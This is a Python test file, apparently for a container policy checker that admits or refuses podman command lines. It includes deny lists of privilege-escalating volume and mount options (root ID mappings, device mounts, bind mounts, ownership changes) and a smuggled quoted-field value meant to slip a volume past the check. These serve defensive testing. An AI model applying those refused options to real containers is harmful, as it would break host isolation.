    from opstend.security.isolated import SBOM, scan_command
    from opstend.workloads import guest_forward
    from opstend.workloads.backends.podman import PodmanBackend
    from opstend.workloads.catalog import load_builtin
    from opstend.workloads.models import Connection
    from opstend.workloads.plan import forwarder_command, one_off_args, podman_plan

    catalog = load_builtin()
    starts: list[list[str]] = []
    for n, (key, adapter) in enumerate(sorted(catalog.items())):
        w = _filled(adapter, f"a{n}")
        if adapter.network.egress_hosts:
            w.network.egress_hosts = list(adapter.network.egress_hosts)
        for start in (True, False):
            starts += _starts([c.argv for c in podman_plan(w, "10.0.0.2", [], start=start)])
        for s in w.services:
            for p in s.ports:
                starts.append(forwarder_command(w, s, p, "10.0.0.2"))
            starts.append(one_off_args(w, s, ["true"], f"{w.id}-once", stdin=True, user="1"))
        if key == "caddy":
            starts.append(entry_image.sealed_argv(w, "caddy:2", ["caddy", "version"]))
            starts.append(entry_service._probe_argv(w, "curl:1", "a.example.org"))
            route = caddy.Route(hostname="a.example.org", upstream="10.0.0.3:80")
            starts.append(entry_service._upstream_argv(w, "curl:1", route, []))
            # An application on the entry's host: the probe joins the network they share.
            near = caddy.Route(hostname="a.example.org", upstream="media-web:80")
            link = Connection(to_workload="media", to_service="web", port=80, reason="entry")
            starts.append(entry_service._upstream_argv(w, "curl:1", near, [link]))
            starts.append(anchor(w))
            way = guest_forward.Way("web", 80, "10.0.0.9", 80)
            starts.append(guest_forward.forwarder_command(w, way, "10.0.0.2", ("10.0.0.1",)))

    class Recorder(Runner):
        async def run(self, argv, **kw):
            starts.append(list(argv))
            return Result(argv, 0, "200 000", "")

    async def probes():
        b, r = PodmanBackend(), Recorder()
        await b.probe_tcp(r, "net", "web", 80)
        await b.probe_http(r, "net", "http://web/")
        await b.probe_https(r, "net", "https://web/", "web", "pem")
        await b.probe_https_egress(r, "net", "example.org", proxy=True)

    asyncio.run(probes())
    starts.append(podman_args("dep", SpecService(name="web", image="img:1"), "img:1"))
    starts.append(scan_command(TRIVY, SBOM, image_id="b" * 64))
    assert len(starts) > 3 * len(catalog)
    for argv in starts:
        check(argv)


def _without(argv, *drop):
    return [a for a in argv if a not in drop]


def test_what_an_earlier_opstend_sends_still_passes_while_the_fleet_updates():
    """A node that updated takes the forwarders, outbound proxy and probes of a leader
    that has not: OpsTend 1.111.4 and earlier sent them without `--userns` (the probes
    also without no-new-privileges)."""
    from opstend.workloads import guest_forward
    from opstend.workloads.catalog import load_builtin
    from opstend.workloads.plan import egress_proxy_plan, forwarder_command

    w = load_builtin()["uptime-kuma"].instantiate("kuma", "Kuma", {}, {})
    s = w.services[0]
    forwarder = _without(forwarder_command(w, s, s.ports[0], "10.0.0.2"), "--userns=auto")
    w.network.egress_hosts = ["example.org"]
    proxy = next(c.argv for c in egress_proxy_plan(w) if c.argv[1] == "run")
    # As 1.111.4 sent it: with volumes for squid's folders, and as root, which changed to
    # squid's user by itself.
    proxy = [a for a in proxy if not a.startswith("--tmpfs=")]
    proxy = ["--cap-add=SETUID,SETGID" if a == "--user=proxy" else a for a in proxy]
    proxy = _without(proxy, "--userns=auto")
    probe = ["podman", "run", "--rm", "--network", "net", "--cap-drop=ALL",
             "docker.io/curlimages/curl:8.15.0", "-sS", "http://web/"]  # fmt: skip
    way = guest_forward.Way("web", 80, "10.0.0.9", 80)
    guest = _without(guest_forward.forwarder_command(w, way, "10.0.0.2"), "--userns=auto")
    for argv in (forwarder, proxy, probe, guest, ["podman", "create", *forwarder[3:]]):
        check(argv)


@pytest.mark.parametrize(
    "extra",
    [
        ["--volume", "data:/data"],
        ["--cap-add=NET_BIND_SERVICE"],
        ["--device", "/dev/dri/renderD128"],
        ["--env", "A=1"],
        ["--userns=auto"],  # then the whole floor is wanted
    ],
)
def test_the_earlier_forms_are_bound_to_their_exact_shape(extra):
    curl = "docker.io/curlimages/curl:8.16.0"
    probe = ["podman", "run", "--rm", "--network", "net", "--cap-drop=ALL", *extra, curl]
    proxy = ["podman", "run", "--detach", "--name", "p", "--cap-drop=ALL",
             "--security-opt=no-new-privileges", *extra, "docker.io/ubuntu/squid:6.6-24.04_edge"]  # fmt: skip
    for argv in (probe, proxy):
        if extra == ["--userns=auto"] and argv is proxy:
            check(argv)  # the full floor
            continue
        with pytest.raises(PermissionError):
            check(argv)
    with pytest.raises(PermissionError):
        check(["podman", "run", "--rm", "--network", "net", curl])  # no --cap-drop=ALL
    with pytest.raises(PermissionError):  # the probe's shape, another image
        check(["podman", "run", "--rm", "--network", "net", "--cap-drop=ALL", "alpine:3"])


def _with_volume(*volume: str) -> list[str]:
    argv = _service_create()
    at = argv.index("--volume")
    return [*argv[:at], *volume, *argv[at + 2 :]]


# The ID mapping of a copy, as `agent_rules._seen_as_by` writes it.
COPY = "idmap=uids=@2147483647-0-65536;gids=@2147483647-0-65536"
# A mapping that is split into two ranges.
SPLIT = "idmap=uids=@2147483647-0-1000#@3000000000-1000-64536;gids=@2147483647-0-65536"


@pytest.mark.parametrize(
    "options",
    [
        "",
        "ro",
        "rw",
        "z",
        "Z",
        "ro,Z",
        "noexec",
        "nodev",
        "nosuid",
        "nocopy",
        "Z,noexec,nodev,nosuid,nocopy",
        COPY,
        f"Z,{COPY}",
        SPLIT,
    ],
)
@pytest.mark.parametrize("flag", ["--volume", "-v", "--volume="])
def test_a_named_volume_with_an_option_opstend_sends_is_mounted(flag, options):
    value = "data:/data" + (f":{options}" if options else "")
    check(_with_volume(flag + value) if flag.endswith("=") else _with_volume(flag, value))


REFUSED_VOLUME_OPTIONS = [
    "U",  # gives every file of the volume to the new container
    "Z,U",
    "exec",
    "dev",
    "suid",
    "shared",
    "idmap",
    "idmap=",
    "idmap=uids=0-0-65536;gids=0-0-65536",  # real root inside the volume
    "idmap=uids=@0-0-65536;gids=@0-0-65536",
    "idmap=uids=@1000-0-65536;gids=@2147483647-0-65536",  # the host's own IDs
    "idmap=uids=@2147483647-0-65536;gids=@65535-0-65536",
    "idmap=uids=@2147483647-1000-65536;gids=@2147483647-0-65536",  # not from 0
    "idmap=uids=2147483647-0-65536;gids=2147483647-0-65536",  # relative form
    "idmap=uids=@2147483647-0-65536",  # groups unmapped
    "idmap=uids=@2147483647-0-0;gids=@2147483647-0-65536",
    "idmap=uids=@4294967000-0-65536;gids=@2147483647-0-65536",  # past the last ID
    f"{COPY};uids=0-0-1",
    f"{COPY},U",
    "ro:Z",
]


@pytest.mark.parametrize("options", REFUSED_VOLUME_OPTIONS)
@pytest.mark.parametrize("flag", ["--volume", "-v", "--volume="])
def test_any_other_option_of_a_named_volume_is_refused(flag, options):
    value = f"data:/data:{options}"
    argv = _with_volume(flag + value) if flag.endswith("=") else _with_volume(flag, value)
    with pytest.raises(PermissionError):
        check(argv)


@pytest.mark.parametrize(
    "fields",
    [
        "src=data,dst=/data",
        "type=volume,source=data,target=/data,ro",
        "type=volume,source=data,destination=/data,ro=true",
        "type=volume,source=data,target=/data,readonly=false",
        "type=volume,source=data,target=/data,rw=true",
        "type=volume,source=data,target=/data,Z",
        "type=volume,source=data,target=/data,z",
        "type=volume,source=data,target=/data,noexec",
        "type=volume,source=data,target=/data,nodev",
        "type=volume,source=data,target=/data,nosuid",
        "type=volume,source=data,target=/data,nocopy",
        "type=volume,source=data,target=/data,relabel=private",
        "type=volume,source=data,target=/data,relabel=shared",
        f"type=volume,source=data,target=/data,{COPY}",
    ],
)
def test_a_named_volume_mounted_with_mount_takes_the_same_options(fields):
    check(_with_volume("--mount", fields))


@pytest.mark.parametrize(
    "option",
    [
        "U",
        "U=true",
        '"U"',
        "chown",
        "volume-opt=device=/",
        "subpath=x",
        "bind-propagation=shared",
        "relabel=other",
        "ro=yes",
        "Z=U",
        "idmap",
        "idmap=",
        "idmap=uids=0-0-65536;gids=0-0-65536",
        "idmap=uids=@1000-0-65536;gids=@2147483647-0-65536",
        "source=other",
        "src=other",
        "type=bind",
    ],
)
def test_any_other_option_of_a_mounted_volume_is_refused(option):
    with pytest.raises(PermissionError):
        check(_with_volume("--mount", f"type=volume,source=data,target=/data,{option}"))


def test_a_quoted_field_does_not_hide_a_volume_behind_a_tmpfs():
    with pytest.raises(PermissionError):
        check(_with_volume("--mount", 'type=tmpfs,"type=volume",source=data,target=/d,U'))


def test_a_copy_as_opstend_writes_it_passes():
    made = [
        "podman",
        "run",
        "--detach",
        "--name",
        "a",
        *_with_volume("--volume", "data:/data:Z")[2:],
    ]
    ids = {"UidMap": ["0:2147483647:65536"], "GidMap": ["0:2147483647:65536"]}
    command = agent_rules.copy_of(made, "b", ids=ids)
    assert command is not None and f"data:/data:Z,{COPY}" in command
    check(command)


@pytest.mark.parametrize("options, kept", [("U", ""), ("Z,U", "Z,"), ("U,ro,noexec", "ro,noexec,")])
def test_a_copy_of_a_container_made_by_hand_leaves_the_change_of_owner_behind(options, kept):
    volume = _with_volume("--volume", f"data:/data:{options}")
    made = ["podman", "run", "--detach", "--name", "a", *volume[2:]]
    ids = {"UidMap": ["0:2147483647:65536"], "GidMap": ["0:2147483647:65536"]}
    command = agent_rules.copy_of(made, "b", ids=ids)
    assert command is not None and f"data:/data:{kept}{COPY}" in command
    check(command)
    plain = agent_rules.copy_of(made, "b")  # no ID mapping to see the volume with
    assert plain is not None and ("data:/data:" + kept.rstrip(",")).rstrip(":") in plain
    check(plain)


@pytest.mark.parametrize(
    "fields, kept",
    [
        ("type=volume,source=data,target=/data", ""),
        ("source=data,target=/data,U", ""),
        ("type=volume,src=data,dst=/data,U=true,ro", "ro"),
        ("type=volume,source=data,target=/data,chown=true,noexec", "noexec"),
    ],
)
@pytest.mark.parametrize("joined", [False, True])
def test_a_copy_of_a_volume_given_with_mount_sees_it_like_one_given_with_volume(
    fields, kept, joined
):
    """(#849) Without the original's mapping the copy could not use the files."""
    mount = [f"--mount={fields}"] if joined else ["--mount", fields]
    made = (
        ["podman", "run", "--detach", "--name", "a", *_with_volume(*mount)[2:]]
        if joined
        else ["podman", "run", "--detach", "--name", "a", *_with_volume("--mount", fields)[2:]]
    )
    ids = {"UidMap": ["0:2147483647:65536"], "GidMap": ["0:2147483647:65536"]}
    command = agent_rules.copy_of(made, "b", ids=ids)
    assert command is not None
    [given] = [
        a.removeprefix("--mount=") for a in command if "target=/data" in a or "dst=/data" in a
    ]
    fields_given = given.split(",")
    assert COPY in fields_given
    assert not {f.partition("=")[0] for f in fields_given} & {"U", "chown"}
    assert not kept or kept in fields_given
    check(command)


@pytest.mark.parametrize("fields", ["type=tmpfs,target=/data", "type=image,source=x,target=/data"])
def test_a_copy_leaves_other_mounts_as_they_are(fields):
    made = ["podman", "run", "--name", "a", "--mount", fields, "img"]
    ids = {"UidMap": ["0:2147483647:65536"], "GidMap": ["0:2147483647:65536"]}
    command = agent_rules.copy_of(made, "b", ids=ids)
    assert command is not None and fields in command
